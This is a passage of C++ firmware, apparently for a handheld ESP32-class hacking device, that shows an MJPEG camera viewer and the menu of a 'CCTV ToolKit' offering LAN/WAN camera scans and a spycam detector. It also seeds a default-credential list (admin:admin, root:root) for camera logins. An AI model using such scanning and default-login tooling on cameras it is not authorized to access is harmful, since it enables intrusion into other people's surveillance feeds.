        String url = buildUrl(streams_[selStream_], cctv_detail::RES_LIST[selResIdx_], selComp_);
        bool back = mjpegViewer(d, url, streams_[selStream_].name);
        if (back) break;   // back to selection menu
        // else selStream_ switched -> relaunch directly
      }
      d.endVideo();          // Tab5: rebuild the permanent canvas for the menu
      d.setAutoBuffer(true); // restore auto-buffering for the menu (no-op while permanent)
    }
  }

  // Serial launch: `mjpeg <idx|url>` jumps straight into the viewer (V1
  // mjpegSerialView). A single viewer call; switching streams exits (matches
  // the V1 serial path, which did not loop).
  void runDirectViewer(Display& d, const String& arg) {
    if (!wifiReady(d)) return;
    if (WiFi.localIP().toString() == "0.0.0.0") { waitAndReturn(d, "Not connected..."); return; }
    d.setAutoBuffer(false); d.endBuffer();
    d.beginVideo();   // Tab5: direct-to-panel frames (see runViewer)
    if (!loadStreams()) loadFallback();
    mjpegSerialList();
    // Optional 2nd token selects resolution: "mjpeg <idx|url> [320|160|1|0]".
    String a = arg; a.trim();
    String first = a, resTok = "";
    { int sp = a.indexOf(' '); if (sp >= 0) { first = a.substring(0, sp); resTok = a.substring(sp + 1); resTok.trim(); } }
    if      (resTok == "320" || resTok == "1") { if (resCount() > 1) selResIdx_ = 1; }
    else if (resTok == "160" || resTok == "0") selResIdx_ = 0;
    bool numeric = first.length() > 0;
    for (size_t i = 0; i < first.length(); ++i) if (!isDigit(first[i])) { numeric = false; break; }
    String url, label;
    if (numeric) {
      int idx = first.toInt();
      if (idx < 0 || idx >= streamCount()) { Serial.println(F("[MJPEG] Bad stream index (see mjpeg_list)")); waitAndReturn(d, "Bad stream index"); d.endVideo(); return; }
      selStream_ = idx;
      url = buildUrl(streams_[idx], cctv_detail::RES_LIST[selResIdx_], selComp_);
      label = streams_[idx].name;
      Serial.printf("[MJPEG] Viewing #%d @%s: %s (BACK to exit)\n", idx, cctv_detail::RES_LIST[selResIdx_], url.c_str());
    } else {
      url = first; label = guessNameFromUrl(first);
      Serial.printf("[MJPEG] Viewer start: %s (BACK to exit)\n", url.c_str());
    }
    mjpegViewer(d, url, label);
    d.endVideo();   // restore the permanent canvas for the menu (Tab5)
    Serial.println(F("[MJPEG] Viewer exited"));
  }

  // ---- main menu ----
  void ensureFiles() {
    storage().mkdirs(CCTV_DIR);
    if (!storage().exists(IP_FILE)) storage().writeText(IP_FILE, "# List of CCTV IP addresses\n# one IP per line, e.g.:\n# 192.168.1.10\n");
    if (!storage().exists(CREDS_FILE)) storage().writeText(CREDS_FILE, "# one per line: user:pass\nadmin:admin\nuser:user\nroot:root\n");
    if (!storage().exists(LIVE_FILE)) storage().writeText(LIVE_FILE, "# name | url\n");
  }
  void menuLoop(Display& d) {
    ensureFiles();
    // enter() only STARTED WiFi.begin() (async): V1's link was resident, ours is brought up on
    // entry, so give the association time before judging it - checking immediately showed a
    // false "Not connected..." although the stream then worked. Abortable with BACK.
    if (WiFi.status() != WL_CONNECTED && storage().cfgStr("wifi_ssid", "").length()) {
      msg(d, "Connecting WiFi...", storage().cfgStr("wifi_ssid", "").c_str(), color::Yellow);
      uint32_t t0 = millis();
      while (WiFi.status() != WL_CONNECTED && millis() - t0 < 8000) { delay(60); if (backPressed()) break; }
    }
    // V1 scanCCTVCameras entry banner: shown when not connected (only SpyCam usable).
    if (WiFi.localIP().toString() == "0.0.0.0") {
      d.clear(theme().menuBg);
      d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
      d.text(lay::px(d, 5), d.height() / 2, "Not connected...");
      d.text(lay::px(d, 5), d.height() / 2 + d.fontHeight(), "Only SpyCam detector");
      d.flush(); delay(1000);
    }
    int sel = 0; bool dirty = true;
    // V1 chooseScanModeMenu labels & order.
    const char* items[] = { "Scan Local (LAN)", "Scan IP unique (WAN)", "Scan from file (SD)",
                            "MJPEG Live Viewer (SD)", "Spycam Detector (WiFi)" };
    const int N = 5;
    Input* in = board().input;
    for (;;) {
      if (dirty) {
        // V1 layout: title at (5,5), separator line, items at y=30+i*16, footer hint.
        d.clear(color::Black);
        d.setText(theme().menuTextFocus, theme().menuBg, lay::title(d));
        d.text(lay::px(d, 5), lay::px(d, 5), "CCTV ToolKit - Mode");
        d.setText(theme().menuTextFocus, theme().menuBg, lay::title(d));
        { int dN = lay::fit(26, (int)d.width() / 6); String dsh; for (int k = 0; k < dN; k++) dsh += '-';
          d.text(lay::px(d, 5), lay::px(d, 5) + d.fontHeight(), dsh.c_str()); }
        for (int i = 0; i < N; i++) {
          int y = lay::px(d, 30) + i * lay::px(d, 16); bool s = (i == sel);
          if (s) { d.fillRect(0, y, d.width(), lay::px(d, 16), theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
          else   { d.setText(theme().menuTextUnfoc, color::Black, lay::title(d)); }
          d.text(lay::px(d, 6), y, uifit::clampX(d, items[i], lay::px(d, 6)).c_str());
        }
        d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
        d.text(lay::px(d, 5), d.height() - lay::px(d, 10), d.width() < 240 ? "^v ENT BACK" : " ^/ v / ENTER / BACKSPACE");
        d.flush(); dirty = false;
      }
      in->update(); Nav n = in->next();
      if (n == Nav::BACK) return;
      if (n == Nav::UP)   { sel = (sel + N - 1) % N; dirty = true; }
      if (n == Nav::DOWN) { sel = (sel + 1) % N; dirty = true; }
      if (n == Nav::SELECT) {
        if (sel == 0) modeLAN(d);
        else if (sel == 1) modeSingle(d);
        else if (sel == 2) modeFromFile(d);
        else if (sel == 3) runViewer(d);
        else if (sel == 4) modeSpycam(d);
        dirty = true;
      }
      delay(8);
    }
  }
};

}  // namespace evil
